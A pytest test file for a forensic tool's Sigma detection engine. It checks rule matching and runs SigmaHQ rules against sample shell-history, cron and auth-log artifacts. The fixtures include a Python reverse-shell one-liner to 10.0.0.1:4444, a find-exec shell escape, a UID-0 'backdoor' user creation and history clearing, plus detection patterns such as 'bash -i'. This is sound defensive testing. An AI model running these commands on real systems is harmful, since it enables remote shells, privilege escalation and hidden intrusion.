# FILE: tests/test_sigma_match.py
"""T-042e: Sigma engine subset and matching against case artifacts (real SigmaHQ rules in tests/data/sigma)."""
import json
import os
from pathlib import Path

import pytest

from analizator.cli import main
from analizator.commands import Case
from analizator.contracts.types import Artifact
from analizator.detect import sigma_match
from analizator.detect.sigma_rule import Unsupported, compile_rule

RULES = Path(__file__).parent / "data" / "sigma"


def rule(detection, logsource=None, **kw):
    return compile_rule({"title": "t", "id": "r1", "level": "high", "logsource": logsource or {},
                         "detection": detection, **kw})


@pytest.mark.parametrize("det,event,hit", [
    ({"s": {"CommandLine|contains": "WHOAMI"}, "condition": "s"}, {"CommandLine": "x whoami y"}, True),
    ({"s": {"CommandLine|contains|cased": "WHOAMI"}, "condition": "s"}, {"CommandLine": "whoami"}, False),
    ({"s": {"Image|endswith": ["/curl", "/wget"]}, "condition": "s"}, {"Image": "/usr/bin/wget"}, True),
    ({"s": {"Image": "/usr/*/py?hon3"}, "condition": "s"}, {"Image": "/usr/local/python3"}, True),
    ({"s": {"Image": "a\\*b"}, "condition": "s"}, {"Image": "aXb"}, False),
    ({"s": {"CommandLine|contains|all": ["a", "b"]}, "condition": "s"}, {"CommandLine": "b only"}, False),
    ({"s": {"CommandLine|re": "^ba(sh|d) -i"}, "condition": "s"}, {"CommandLine": "bash -i >&"}, True),
    ({"s": {"User": None}, "condition": "s"}, {"User": ""}, True),
    ({"s": {"User|exists": False}, "condition": "s"}, {"CommandLine": "x"}, True),
    ({"s": {"pid|gt": 100}, "condition": "s"}, {"pid": 4242}, True),
    ({"s": ["evil", "worse"], "condition": "s"}, {"message": "very EVIL line"}, True),
    ({"a": {"x": "1"}, "b": {"y": "2"}, "f": {"z": "3"}, "condition": "(a or b) and not f"},
     {"x": "1", "z": "3"}, False),
    ({"sel_a": {"x": "1"}, "sel_b": {"y": "2"}, "condition": "1 of sel_*"}, {"y": "2"}, True),
    ({"sel_a": {"x": "1"}, "sel_b": {"y": "2"}, "condition": "all of them"}, {"y": "2"}, False),
    ({"s": [{"x": "1"}, {"y": "2"}], "condition": "s"}, {"y": "2"}, True),
    ({"s": {"CommandLine|windash|contains": "-enc"}, "condition": "s"}, {"CommandLine": "p /enc x"}, True),
])
def test_engine(det, event, hit):
    assert rule(det).match(event) is hit


@pytest.mark.parametrize("det", [
    {"s": {"x|base64offset|contains": "a"}, "condition": "s"},
    {"s": {"x": "1"}, "condition": "s | count() by y > 5"},
    {"s": {"x": "1"}, "condition": "s and missing"},
    {"s": {"x": "1"}, "condition": "(s"},
    {"s": {"x": "1"}, "condition": "s; drop"},
])
def test_unsupported_is_refused_whole(det):
    with pytest.raises(Unsupported):
        rule(det)


def a(i, kind, path, data, module="unix.shell"):
    return {"id": i, "module": module, "kind": kind, "source_path": path, "timestamp_ns": 1_700_000_000 * 10**9 + i,
            "data": data, "attack": []}


ARTS = [
    a(1, "shell_command", "/home/jan/.bash_history", {"command": "history -c", "user": "jan"}),
    a(2, "shell_command", "/home/jan/.bash_history",
      {"command": "python3 -c 'import socket,pty;s=socket.socket();s.connect((\"10.0.0.1\",4444));pty.spawn(\"sh\")'"}),
    a(3, "cron_job", "/var/spool/cron/crontabs/root", {"command": "find . -exec /bin/sh -c id ; -quit"}, "unix.cron"),
    a(4, "shell_command", "/Users/anna/.zsh_history", {"command": "history -c"}),
    a(5, "auth_event", "/var/log/auth.log", {"program": "useradd", "line":
      "Dec  1 10:00:00 h useradd[1]: new user: name=backdoor, UID=0, GID=0, home=/root, shell=/bin/bash"}, "linux.auth"),
    a(6, "shell_command", "/home/jan/.bash_history", {"command": "ls -la"}),
]


def test_real_rules_against_artifacts():
    rs = sigma_match.load_rules(str(RULES))
    assert len(rs.rules) == 10 and rs.skipped == {}  # 4 windows rules (T-056) never fit these events
    hits = {(m.data["artifact_id"], m.data["title"]) for m in sigma_match.match(rs.rules, ARTS)}
    assert hits == {(1, "Linux Command History Tampering"), (2, "Python Reverse Shell Execution Via PTY And Socket Modules"),
                    (3, "Shell Execution via Find - Linux"), (5, "Privileged User Has Been Created")}
    ms = {m.data["artifact_id"]: m for m in sigma_match.match(rs.rules, ARTS)}
    assert ms[2].data["image_guessed"] is True and ms[2].data["severity"] == "high"
    assert ms[1].attack == ("T1070.003",) and ms[1].timestamp_ns == ARTS[0]["timestamp_ns"]
    assert sigma_match.guess_image("FOO=1 sudo -u x id") == "/usr/bin/sudo"


def test_cli_sigma_match_stores_once(tmp_path, capsys):
    path = str(tmp_path / "c.noindex")
    case = Case(path, "examiner-1", False)
    for x in ARTS:
        case.db.add_artifact(Artifact(x["module"], x["kind"], x["source_path"], x["timestamp_ns"], x["data"]))
    case.close()
    assert main(["sigma-match", "--case", path, "--rules", str(RULES), "--json"]) == 0
    out = json.loads(capsys.readouterr().out)
    assert out["matches"] == 4 and out["stored"] is True
    assert main(["sigma-match", "--case", path, "--rules", str(RULES), "--json"]) == 0
    assert json.loads(capsys.readouterr().out)["matches"] == 0  # already recorded
    events = [json.loads(x)["event"] for x in open(os.path.join(path, "audit.jsonl"))]
    assert [e["action"] for e in events[-2:]] == ["sigma_match", "sigma_match"]
    assert events[-2]["details"]["matches"] == 4
    assert main(["sigma-match", "--case", path, "--rules", str(tmp_path / "nope")]) != 0
